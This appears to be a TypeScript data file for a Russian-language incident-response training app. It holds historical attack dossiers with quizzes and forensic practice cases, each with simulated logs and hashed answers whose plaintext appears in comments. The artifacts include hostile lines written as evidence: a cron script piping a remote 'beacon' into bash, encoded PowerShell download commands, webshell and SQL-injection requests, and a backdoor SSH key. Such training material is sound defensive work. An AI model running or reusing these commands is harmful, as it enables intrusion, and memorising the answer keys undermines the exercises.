import type { IncidentDossier, PracticeCase } from '../types';
import { hashWithSalt } from '../utils/cryptoValidator';

export const DAILY_INCIDENT_DOSSIERS: IncidentDossier[] = [
  {
    id: 'dossier_stuxnet',
    title: 'ОПЕРАЦИЯ «ОЛИМПИЙСКИЕ ИГРЫ»: STUXNET',
    year: 2010,
    target: 'Ядерный объект в Натанзе (Иран), центрифуги обогащения урана IR-1',
    threatActor: 'Государственные спецслужбы (Equation Group / NSA & Unit 8200)',
    impact: 'Физическое разрушение ~1000 газовых центрифуг, отбросившее ядерную программу страны на несколько лет без объявления войны.',
    dossierSummary: 'Первое в истории кибероружие физического поражения. Червь преодолел воздушный зазор (Air-Gap) изолированного секретного объекта через зараженную флешку инженера и выборочно атаковал ПЛК Siemens Simatic S7-300.',
    rootCause: 'Использование связки из 4 неизвестных ранее уязвимостей нулевого дня (0-day), включая LNK-уязвимость ярлыков Windows (CVE-2010-2568), украденных цифровых сертификатов Realtek/JMicron и отсутствия проверки целостности прошивок промышленных контроллеров.',
    killChainSteps: [
      '1. Initial Access: Заражение через USB-накопитель сотрудника подрядной организации (обход Air-Gap).',
      '2. Execution: Эксплуатация 0-day в парсере иконок ярлыков .lnk проводника Windows без участия пользователя.',
      '3. Lateral Movement: Распространение по локальной сети через уязвимости RPC/SMB (MS08-067) и сетевые принтеры.',
      '4. Target Discovery: Сканирование сети на наличие специфического софта Siemens Step 7 и контроллеров частоты вращения.',
      '5. Physical Sabotage: Замена контрольного кода ПЛК с периодическим раскручиванием роторов центрифуг до критических скоростей с одновременной подменой данных датчиков для операторов мониторинга.'
    ],
    postMortemLessons: [
      'Изоляция сети (Air-Gap) не гарантирует 100% безопасность при наличии человеческого фактора и съемных носителей.',
      'Внедрение криптографической подписи прошивок и логики промышленных контроллеров (PLC code integrity verification).',
      'Ограничение и строгий запрет на подключение неавторизованных USB-устройств через Group Policy и физические блокираторы портов.',
      'Принцип независимой физической телеметрии: показания датчиков аварийного отключения должны дублироваться по отдельным аналоговым каналам.'
    ],
    verdictQuestion: {
      id: 'v_stuxnet',
      question: 'Какая критическая архитектурная иллюзия была разрушена атакой червя Stuxnet?',
      options: [
        'Иллюзия о том, что полная физическая изоляция сети (Air-Gap) защищает от целевых кибератак',
        'Иллюзия о надежности операционной системы Linux',
        'Иллюзия о невозможности отправки фишинговых писем',
        'Иллюзия о бесполезности антивирусного ПО'
      ],
      correctIndex: 0,
      explanation: 'Stuxnet доказал, что воздушный зазор (Air-Gap) легко преодолевается через цепочки поставок (Supply Chain) и доверенные съемные накопители сотрудников.',
      topicTags: ['air-gap', 'scada', 'stuxnet', 'supply-chain']
    }
  },
  {
    id: 'dossier_solarwinds',
    title: 'АТАКА НА ЦЕПОЧКУ ПОСТАВОК: SOLARWINDS SUNBURST',
    year: 2020,
    target: 'ПО Orion от SolarWinds, скомпрометировавшее Министерство финансов США, Госдеп, Microsoft, FireEye и более 18 000 организаций',
    threatActor: 'APT29 (Cozy Bear / СВР РФ)',
    impact: 'Один из крупнейших инцидентов кибершпионажа в истории. Злоумышленники месяцами имели скрытый доступ к стратегическим сетям мировых правительств.',
    dossierSummary: 'Злоумышленники внедрились в процесс непрерывной сборки ПО (CI/CD pipeline) компании SolarWinds и встроили бэкдор SUNBURST в официальное обновление программы мониторинга сетей Orion, подписанное легитимным цифровым сертификатом компании.',
    rootCause: 'Компрометация внутренних сборочных серверов (Build Pipeline) и слабая сегментация сред разработки, позволившая модифицировать исходный код прямо перед компиляцией.',
    killChainSteps: [
      '1. Initial Compromise: Проникновение в сеть SolarWinds через слабые учетные данные (включая печально известный пароль "solarwinds123" на стороннем ресурсе) и компрометацию учетных записей.',
      '2. Build Injection: Развертывание плагина Sunspot в среде сборки, который на лету подменял исходный код файла SolarWinds.Orion.Core.BusinessLayer.dll перед генерацией релиза.',
      '3. Supply Chain Distribution: Рассылка подписанного легитимным сертификатом вредоносного апдейта клиентам через штатный сервер обновлений.',
      '4. Stealth Command & Control: Бэкдор ожидал 2 недели перед активацией, проверял наличие защитных систем и маскировал C2-трафик под легитимный протокол Orion Improvement Program.'
    ],
    postMortemLessons: [
      'Внедрение концепции воспроизводимых и изолированных сборок (Hermetic & Reproducible Builds).',
      'Обязательное использование SBOM (Software Bill of Materials) для прозрачности компонентов цепочки поставок.',
      'Архитектура Zero Trust: даже доверенное корпоративное ПО мониторинга не должно иметь неограниченных сетевых прав на связь с внешним интернетом.'
    ],
    verdictQuestion: {
      id: 'v_solarwinds',
      question: 'Почему антивирусные системы и фаерволы тысяч компаний не заблокировали бэкдор SUNBURST при установке?',
      options: [
        'Вредоносный код был скомпилирован внутри официального обновления и подписан подлинным доверенным цифровым сертификатом разработчика',
        'Бэкдор был написан на ассемблере и весил 1 байт',
        'В компаниях были полностью отключены все средства защиты',
        'Атака проводилась исключительно через спутниковую связь'
      ],
      correctIndex: 0,
      explanation: 'Это классическая атака на цепочку поставок (Supply Chain): жертвы сами установили обновление, так как оно пришло по официальному каналу и имело валидную цифровую подпись доверенного вендора.',
      topicTags: ['supply-chain', 'cicd', 'solarwinds']
    }
  },
  {
    id: 'dossier_equifax',
    title: 'УТЕЧКА ВЕКА: КРЕДИТНОЕ БЮРО EQUIFAX',
    year: 2017,
    target: 'Кредитное бюро Equifax (утечка персональных данных 147 миллионов граждан: SSN, даты рождения, номера водительских прав и кредитных карт)',
    threatActor: 'Хакерская группировка 54-го исследовательского института НОАК (Китай)',
    impact: 'Убытки компании свыше $1.4 млрд в виде штрафов и судебных соглашений, отставка руководства.',
    dossierSummary: 'Атака началась с эксплуатации известной критической уязвимости в веб-фреймворке Apache Struts (CVE-2017-5638). Патч от разработчиков вышел за 2 месяца до взлома, но из-за отсутствия актуальной инвентаризации серверов портал споров не был обновлен.',
    rootCause: 'Полный провал управления уязвимостями (Patch Management) и отсутствие инвентаризации IT-активов. Внутренняя сеть не была сегментирована, а данные хранились в незашифрованном виде.',
    killChainSteps: [
      '1. Reconnaissance: Сканирование открытых IP-диапазонов на уязвимость Apache Struts Parser (CVE-2017-5638).',
      '2. Exploitation: Отправка специально сформированного заголовка Content-Type с OGNL-инъекцией, предоставившей удаленное выполнение кода (RCE) на веб-сервере.',
      '3. Privilege Escalation & Pivoting: Обнаружение на веб-сервере файла конфигурации с незашифрованными учетными данными администратора к десяткам внутренних баз данных.',
      '4. Data Exfiltration: Медленное скачивание гигабайтов конфиденциальных таблиц через зашифрованные каналы на протяжении 76 дней (установленный TLS-инспектор не работал из-за просроченного сертификата).'
    ],
    postMortemLessons: [
      'Непрерывная инвентаризация активов (Asset Discovery) — нельзя защитить то, о существовании чего вы не знаете.',
      'Строгий SLA на установку патчей безопасности для критических уязвимостей RCE (не более 48-72 часов).',
      'Запрет хранения открытых паролей в коде и конфигах веб-приложений (использование Vault / Secrets Manager).',
      'Мониторинг сертификатов на средствах инспекции трафика (просроченный сертификат ослепил систему обнаружения вторжений IDS на 9 месяцев).'
    ],
    verdictQuestion: {
      id: 'v_equifax',
      question: 'Какой ключевой фактор позволил злоумышленникам незаметно выкачивать терабайты данных из Equifax в течение 76 дней?',
      options: [
        'На средстве сетевой инспекции трафика просрочился SSL-сертификат, из-за чего IDS перестала расшифровывать исходящий трафик',
        'Злоумышленники физически вынесли жесткие диски из дата-центра',
        'Трафик маскировался под видеопоток YouTube',
        'В дата-центре было отключено электричество'
      ],
      correctIndex: 0,
      explanation: 'Сенсоры IDS не анализировали трафик, потому что внутренний сертификат расшифровки истек за 9 месяцев до атаки и никто не обратил на это внимания.',
      topicTags: ['ids', 'tls-inspection', 'patch-management']
    }
  }
];

export const READY_MADE_PRACTICE_CASES: PracticeCase[] = [
  {
    id: 'case_linux_suid_cron',
    title: 'ДЕЛО №01: «ПРИЗРАК В CRON» (Linux Privilege Escalation & Backdoor)',
    sectorId: 0,
    difficulty: 'Medium',
    tracks: ['blue', 'red'],
    targetSystem: 'Ubuntu 22.04 LTS (Хост: prod-db-replica-02)',
    scenario: 'SOC-аналитик зафиксировал подозрительную загрузку процессора на реплике базы данных. Администратор утверждает, что сервер никто не трогал. Необходимо провести криминалистический анализ хоста, выявить точку закрепления злоумышленника, найти вредоносный бинарник и сформировать отчет.',
    artifactsLogs: [
      {
        filename: '/var/log/auth.log',
        content: `Oct 28 01:12:04 prod-db sshd[4401]: Accepted password for backup_svc from 185.220.101.5 port 55102 ssh2
Oct 28 01:12:15 prod-db sudo: pam_unix(sudo:auth): authentication failure; logname=backup_svc uid=1002 euid=0 tty=/dev/pts/0
Oct 28 01:14:22 prod-db su[4510]: Successful su for root by backup_svc
Oct 28 01:14:40 prod-db useradd[4555]: new user: name=dark_admin, UID=0, GID=0, home=/root, shell=/bin/bash`
      },
      {
        filename: '/etc/crontab',
        content: `# /etc/crontab: system-wide crontab
SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

# m h dom mon dow user  command
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
*/10 *  * * *   root    /tmp/.hidden_daemon/syncer.sh > /dev/null 2>&1  # <-- [ПОДОЗРИТЕЛЬНАЯ ЗАПИСЬ!]`
      },
      {
        filename: '/tmp/.hidden_daemon/syncer.sh',
        content: `#!/bin/bash
# Network sync agent
chmod 4755 /usr/local/bin/net_diagnostic
curl -s http://185.220.101.5:8080/beacon?host=$(hostname) | bash`
      }
    ],
    tasks: [
      {
        id: 'task_c1_1',
        description: 'Какая скомпрометированная учетная запись использовалась для первоначального входа по SSH?',
        expectedHash: 'f91e0420ad2a538afeac602017127c990e291b40fc0f74c9e39aee59e701e423', // backup_svc
        hint: 'Посмотрите первую строку файла /var/log/auth.log'
      },
      {
        id: 'task_c1_2',
        description: 'Укажите полный путь к бинарному файлу, на который злоумышленник установил права SUID (4755) для закрепления привилегий.',
        expectedHash: '916eaa68bde02d493096d6fde63d7110e4019a3350999c0fd4606d91f165f9ea', // /usr/local/bin/net_diagnostic
        hint: 'Изучите скрипт в /tmp/.hidden_daemon/syncer.sh'
      },
      {
        id: 'task_c1_3',
        description: 'Какой C2 IP-адрес злоумышленника использовался для передачи команд через curl?',
        expectedHash: '902d1f2abee32c44c79c56f71c4e4f0c88187be53ce2844dbbdfd57c10e6f57b', // 185.220.101.5
        hint: 'Адрес указан в auth.log и в строке curl скрипта syncer.sh'
      }
    ]
  },
  {
    id: 'case_windows_registry_persistence',
    title: 'ДЕЛО №02: «АНАТЕМА В РЕЕСТРЕ» (Windows Persistence & Hidden Service)',
    sectorId: 0,
    difficulty: 'Easy',
    tracks: ['blue', 'purple'],
    targetSystem: 'Windows Server 2022 Datacenter (Хост: WIN-CORP-AD01)',
    scenario: 'Сотрудник открыл фишинговое резюме кандидата в формате .xlsm с включенными макросами. Через 15 минут в SIEM пришел алерт о создании неизвестной службы. Проведите расследование кустов реестра и журналов безопасности.',
    artifactsLogs: [
      {
        filename: 'Security_Event_Log_EventID_7045.txt',
        content: `Log Name:      System
Source:        Service Control Manager
Event ID:      7045
Level:         Information
User:          SYSTEM
Description:
A new service was installed in the system.
Service Name:  WindowsDefenderUpdateAgent_Helper
Service File Name:  C:\\Users\\Public\\updater_helper.exe --silent --svc
Service Type:  user mode service
Service Start Type:  auto start
Service Account:  LocalSystem`
      },
      {
        filename: 'Registry_HKLM_Run_Dump.reg',
        content: `[HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run]
"SecurityHealth"="C:\\Windows\\system32\\SecurityHealthSystray.exe"
"OneDrive"="C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe /background"
"WinUpdateAgent"="powershell.exe -WindowStyle Hidden -Enc aQB3AHIAIAAtAHUAcgBpACAAaAB0AHQAcAA6AC8ALwBtAGEAbABpAGMAaQBvAHUAcwAuAHgAeQB6AC8AcABheQBsAG8AYQBkAA=="`
      }
    ],
    tasks: [
      {
        id: 'task_c2_1',
        description: 'Какое имя носит вредоносная служба, установленная в системе (Event ID 7045)?',
        expectedHash: 'a751702d22df0f48ca2a23be1b0b8bbc66ce8a3d8a15c8f4583b2dcc38e0ca50', // WindowsDefenderUpdateAgent_Helper
        hint: 'Посмотрите поле Service Name в логе'
      },
      {
        id: 'task_c2_2',
        description: 'Какой вредоносный бинарник исполняется от имени LocalSystem?',
        expectedHash: 'de2b29779b74d40b12c386568cb3885d28a3f98fd5ae82bcd74bdbeee549af23', // C:\Users\Public\updater_helper.exe
        acceptedHashes: [
          'de2b29779b74d40b12c386568cb3885d28a3f98fd5ae82bcd74bdbeee549af23',
          '4c06500b42e0854c5fc68c8fb2e3330e1dadf6146f27dddbc37a8ed99fd392a6' // c:/users/public/updater_helper.exe
        ],
        hint: 'Поле Service File Name'
      }
    ]
  },
  {
    id: 'case_web_sqli_webshell',
    title: 'ДЕЛО №03: «ТЕНЬ В ACCESS.LOG» (Web SQLi & Webshell)',
    sectorId: 1,
    difficulty: 'Medium',
    tracks: ['red', 'purple'],
    targetSystem: 'Ubuntu 22.04 LTS / Nginx 1.24 + PHP-FPM (Хост: WEB-PROD-02)',
    scenario: 'Мониторинг зафиксировал аномальную нагрузку на базу данных интернет-магазина и подозрительные ответы 200 OK из каталога загрузок на сервере WEB-PROD-02. Проанализируйте журналы Nginx и PHP-FPM, чтобы восстановить цепочку атаки от SQL-инъекции до загрузки веб-шелла.',
    artifactsLogs: [
      {
        filename: 'nginx_access.log',
        content: `192.0.2.45 - - [28/Oct/2026:14:02:11 +0000] "GET / HTTP/1.1" 200 4512 "-" "Mozilla/5.0"
198.51.100.14 - - [28/Oct/2026:14:03:02 +0000] "GET /wp-login.php HTTP/1.1" 404 162 "-" "python-requests/2.31.0"
198.51.100.14 - - [28/Oct/2026:14:03:03 +0000] "GET /.env HTTP/1.1" 404 162 "-" "python-requests/2.31.0"
198.51.100.14 - - [28/Oct/2026:14:03:05 +0000] "GET /phpmyadmin/ HTTP/1.1" 404 162 "-" "python-requests/2.31.0"
203.0.113.77 - - [28/Oct/2026:14:05:19 +0000] "GET /api/v1/products?id=1 HTTP/1.1" 200 1240 "-" "Mozilla/5.0"
203.0.113.77 - - [28/Oct/2026:14:05:44 +0000] "GET /api/v1/products?id=1%27%20UNION%20SELECT%201,table_name,3%20FROM%20information_schema.tables-- HTTP/1.1" 200 3890 "-" "sqlmap/1.7.2"
203.0.113.77 - - [28/Oct/2026:14:06:12 +0000] "POST /api/v1/upload HTTP/1.1" 200 94 "-" "curl/8.4.0"
203.0.113.77 - - [28/Oct/2026:14:06:30 +0000] "GET /uploads/cache_img.php?cmd=id HTTP/1.1" 200 68 "-" "curl/8.4.0"
203.0.113.77 - - [28/Oct/2026:14:06:48 +0000] "GET /uploads/cache_img.php?cmd=cat%20/etc/passwd HTTP/1.1" 200 1742 "-" "curl/8.4.0"`
      },
      {
        filename: 'php_fpm_error.log',
        content: `[28-Oct-2026 14:05:43] WARNING: [pool www] child 4812 said into stderr: "NOTICE: PHP message: SQLSTATE[42000]: Syntax error near ''' at line 1 in /var/www/html/api/v1/products.php"
[28-Oct-2026 14:06:30] WARNING: [pool www] child 4815 said into stderr: "NOTICE: PHP message: Undefined array key 'debug' in /var/www/html/uploads/cache_img.php on line 3"
[28-Oct-2026 14:06:30] NOTICE: [pool www] child 4815 executed shell_exec() from /var/www/html/uploads/cache_img.php (uid=33 www-data)`
      }
    ],
    tasks: [
      {
        id: 'task_c3_1',
        description: 'Укажите IP-адрес атакующего, который эксплуатировал SQL-инъекцию и вызывал веб-шелл.',
        expectedHash: hashWithSalt('203.0.113.77'), // 203.0.113.77
        hint: 'Отфильтруйте в nginx_access.log запросы со статусом 200 OK, отличные от фонового сканера 404.'
      },
      {
        id: 'task_c3_2',
        description: 'Какой эндпоинт API был уязвим к SQL-инъекции (UNION SELECT)?',
        expectedHash: hashWithSalt('/api/v1/products'), // /api/v1/products
        acceptedHashes: [
          hashWithSalt('/api/v1/products'),
          hashWithSalt('api/v1/products')
        ],
        hint: 'Посмотрите URL перед параметром ?id= в строке с UNION SELECT.'
      },
      {
        id: 'task_c3_3',
        description: 'Укажите путь к загруженному веб-шеллу на сервере.',
        expectedHash: hashWithSalt('/var/www/html/uploads/cache_img.php'), // /var/www/html/uploads/cache_img.php
        acceptedHashes: [
          hashWithSalt('/var/www/html/uploads/cache_img.php'),
          hashWithSalt('/uploads/cache_img.php'),
          hashWithSalt('cache_img.php')
        ],
        hint: 'Полный путь указан в php_fpm_error.log, а относительный — в nginx_access.log.'
      }
    ]
  },
  {
    id: 'case_phishing_email_powershell',
    title: 'ДЕЛО №04: «ПИСЬМО ИЗ БУХГАЛТЕРИИ» (Phishing Headers & Sysmon PowerShell)',
    sectorId: 2,
    difficulty: 'Medium',
    tracks: ['blue', 'purple'],
    targetSystem: 'Windows 11 Enterprise + Sysmon (Хост: FIN-WS-14)',
    scenario: 'Сотрудник финансового отдела на рабочей станции FIN-WS-14 открыл документ из письма якобы от внутренней бухгалтерии. Спустя несколько секунд Sysmon зафиксировал запуск скрытого PowerShell и исходящее соединение с неизвестным внешним доменом. Проведите триаж заголовков письма и телеметрии Sysmon.',
    artifactsLogs: [
      {
        filename: 'phishing_headers.eml',
        content: `Return-Path: <bounce@mail-verify-corp.ru>
Received: from mail.mail-verify-corp.ru (198.51.100.88) by mx.target.corp with ESMTP id 9A4F2C; Wed, 28 Oct 2026 09:14:02 +0300
Authentication-Results: mx.target.corp; spf=fail (sender IP is 198.51.100.88) smtp.mailfrom=bounce@mail-verify-corp.ru; dkim=none; dmarc=fail (p=REJECT) header.from=target.corp
From: Бухгалтерия <fin@target.corp>
To: accountant@target.corp
Subject: СРОЧНО: Акт сверки за октябрь (вложение)
MIME-Version: 1.0
Content-Type: application/vnd.ms-word.document.macroEnabled.12; name="Akt_Sverki_Oct.docm"`
      },
      {
        filename: 'Sysmon_EventID_1_3.log',
        content: `EventID: 1 (Process Create)
UtcTime: 2026-10-28 06:16:11.402
Image: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe
CommandLine: powershell.exe -NoP -W Hidden -Enc aQBlAHgAIAAoAEkAVwBSACAALQBVAHIAaQAgACcAaAB0AHQAcAA6AC8ALwBjAGQAbgAtAHUAcABkAGEAdABlAC0AcwB5AG4AYwAuAHIAdQAvAHAAYQB5AGwAbwBhAGQALgBwAHMAMQAnACkA
ParentImage: C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE
User: TARGET\\accountant

EventID: 3 (Network connection detected)
UtcTime: 2026-10-28 06:16:12.890
Image: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe
Protocol: tcp
SourceIp: 10.20.4.14
DestinationHostname: cdn-update-sync.ru
DestinationPort: 443`
      }
    ],
    tasks: [
      {
        id: 'task_c4_1',
        description: 'Укажите реальный IP-адрес отправителя фишингового письма из заголовков Received / SPF.',
        expectedHash: hashWithSalt('198.51.100.88'), // 198.51.100.88
        hint: 'Проверьте заголовок Received и результат проверки spf=fail в phishing_headers.eml.'
      },
      {
        id: 'task_c4_2',
        description: 'Какой домен использовался злоумышленником в Return-Path для рассылки поддельного письма?',
        expectedHash: hashWithSalt('mail-verify-corp.ru'), // mail-verify-corp.ru
        acceptedHashes: [
          hashWithSalt('mail-verify-corp.ru'),
          hashWithSalt('mail.mail-verify-corp.ru')
        ],
        hint: 'Посмотрите домен после @ в поле Return-Path.'
      },
      {
        id: 'task_c4_3',
        description: 'К какому внешнему домену (C2 / серверу полезной нагрузки) обратился процесс powershell.exe по порту 443?',
        expectedHash: hashWithSalt('cdn-update-sync.ru'), // cdn-update-sync.ru
        hint: 'Изучите событие Sysmon EventID 3 (поле DestinationHostname).'
      }
    ]
  },
  {
    id: 'case_ssh_cron_persistence',
    title: 'ДЕЛО №05: «СКРЫТЫЙ КЛЮЧ В CRON» (SSH Brute-Force & Cron Persistence)',
    sectorId: 2,
    difficulty: 'Medium',
    tracks: ['blue', 'red'],
    targetSystem: 'Debian 12 Bookworm (Хост: prod-bastion-01)',
    scenario: 'Мониторинг бастион-хоста prod-bastion-01 зафиксировал серию неудачных попыток входа по SSH, за которой последовала успешная авторизация сервисной учетной записи и нештатная исходящая активность каждые 5 минут. Изучите журналы auth.log, SSH-ключи и задания cron для выявления вектора компрометации и точки закрепления.',
    artifactsLogs: [
      {
        filename: '/var/log/auth.log',
        content: `Oct 28 02:14:01 prod-bastion-01 sshd[8102]: Failed password for deploy_bot from 198.51.100.64 port 51904 ssh2
Oct 28 02:14:05 prod-bastion-01 sshd[8102]: message repeated 14 times: [ Failed password for deploy_bot from 198.51.100.64 port 51904 ssh2 ]
Oct 28 02:14:19 prod-bastion-01 sshd[8119]: Accepted password for deploy_bot from 198.51.100.64 port 51922 ssh2
Oct 28 02:14:19 prod-bastion-01 sshd[8119]: pam_unix(sshd:session): session opened for user deploy_bot(uid=1008) by (uid=0)
Oct 28 02:15:02 prod-bastion-01 sudo[8140]: deploy_bot : TTY=pts/1 ; PWD=/home/deploy_bot ; USER=root ; COMMAND=/bin/sh`
      },
      {
        filename: '/home/deploy_bot/.ssh/authorized_keys',
        content: `ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBuildDeployKey01 ci-runner@internal.corp
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMk9xAttackBackdoorKey ops-recovery@198.51.100.64`
      },
      {
        filename: '/etc/cron.d/sys-telemetry',
        content: `# Added at Oct 28 02:15:44
SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin
*/5 * * * * root /var/tmp/.metric_sync 198.51.100.64:4444 >/dev/null 2>&1`
      }
    ],
    tasks: [
      {
        id: 'task_c5_1',
        description: 'Укажите внешний IP-адрес атакующего, с которого выполнялся перебор и вход по SSH.',
        expectedHash: hashWithSalt('198.51.100.64'), // 198.51.100.64
        hint: 'Проверьте строки Failed password и Accepted password в /var/log/auth.log.'
      },
      {
        id: 'task_c5_2',
        description: 'Какая учетная запись была скомпрометирована при входе по SSH?',
        expectedHash: hashWithSalt('deploy_bot'), // deploy_bot
        hint: 'Имя пользователя указано после "Accepted password for" в /var/log/auth.log.'
      },
      {
        id: 'task_c5_3',
        description: 'Укажите путь к файлу cron-задания, созданному для закрепления в системе.',
        expectedHash: hashWithSalt('/etc/cron.d/sys-telemetry'), // /etc/cron.d/sys-telemetry
        acceptedHashes: [
          hashWithSalt('/etc/cron.d/sys-telemetry'),
          hashWithSalt('sys-telemetry')
        ],
        hint: 'Изучите заголовок третьего артефакта в каталоге /etc/cron.d/.'
      }
    ]
  },
  {
    id: 'case_ad_kerberoasting',
    title: 'ДЕЛО №06: «БИЛЕТ НА RC4» (Active Directory Kerberoasting — Event ID 4769)',
    sectorId: 2,
    difficulty: 'Hard',
    tracks: ['red', 'blue'],
    targetSystem: 'Windows Server 2022 Domain Controller (Хост: DC01.CORP.LOCAL)',
    scenario: 'Контроллер домена DC01.CORP.LOCAL зафиксировал всплеск запросов сервисных билетов Kerberos (TGS) с устаревшим алгоритмом шифрования со стороны рабочей станции сотрудника. Проанализируйте журналы безопасности Active Directory, чтобы выявить источник атаки Kerberoasting, целевой SPN и тип шифрования билета.',
    artifactsLogs: [
      {
        filename: 'Security_EventLog_4624_4672.txt',
        content: `Log Name:      Security
Event ID:      4624
TimeCreated:   2026-10-28T04:11:08Z
SubjectUserName: -
TargetUserName:  j.miller@CORP.LOCAL
LogonType:       3
IpAddress:       10.20.15.42
WorkstationName: WS-DEV-15

Log Name:      Security
Event ID:      4672
TimeCreated:   2026-10-28T04:18:45Z
SubjectUserName: svc_mssql
SubjectDomainName: CORP
PrivilegeList:   SeDebugPrivilege SeImpersonatePrivilege`
      },
      {
        filename: 'Security_EventLog_4769_Kerberos.txt',
        content: `Log Name:      Security
Source:        Microsoft-Windows-Security-Auditing
Event ID:      4769
TimeCreated:   2026-10-28T04:12:31Z
Task Category: Kerberos Service Ticket Operations
AccountName:   j.miller@CORP.LOCAL
ServiceName:   MSSQLSvc/sql01.corp.local:1433
TargetAccount: svc_mssql
ClientAddress: ::ffff:10.20.15.42
TicketOptions: 0x40810000
TicketEncryptionType: 0x17
Status:        0x0`
      }
    ],
    tasks: [
      {
        id: 'task_c6_1',
        description: 'Укажите IP-адрес рабочей станции, с которой выполнялся запрос сервисного билета Kerberos (TGS).',
        expectedHash: hashWithSalt('10.20.15.42'), // 10.20.15.42
        hint: 'Проверьте поле IpAddress в событии 4624 и ClientAddress в событии 4769.'
      },
      {
        id: 'task_c6_2',
        description: 'Укажите целевой SPN (ServiceName) или сервисную учетную запись, атакованную методом Kerberoasting.',
        expectedHash: hashWithSalt('MSSQLSvc/sql01.corp.local:1433'), // MSSQLSvc/sql01.corp.local:1433
        acceptedHashes: [
          hashWithSalt('MSSQLSvc/sql01.corp.local:1433'),
          hashWithSalt('svc_mssql')
        ],
        hint: 'Посмотрите поля ServiceName и TargetAccount в журнале Event ID 4769.'
      },
      {
        id: 'task_c6_3',
        description: 'Какой шестнадцатеричный код типа шифрования билета (TicketEncryptionType / RC4-HMAC) указывает на Kerberoasting?',
        expectedHash: hashWithSalt('0x17'), // 0x17
        acceptedHashes: [
          hashWithSalt('0x17'),
          hashWithSalt('rc4'),
          hashWithSalt('rc4-hmac')
        ],
        hint: 'Изучите поле TicketEncryptionType в событии 4769.'
      }
    ]
  }
];
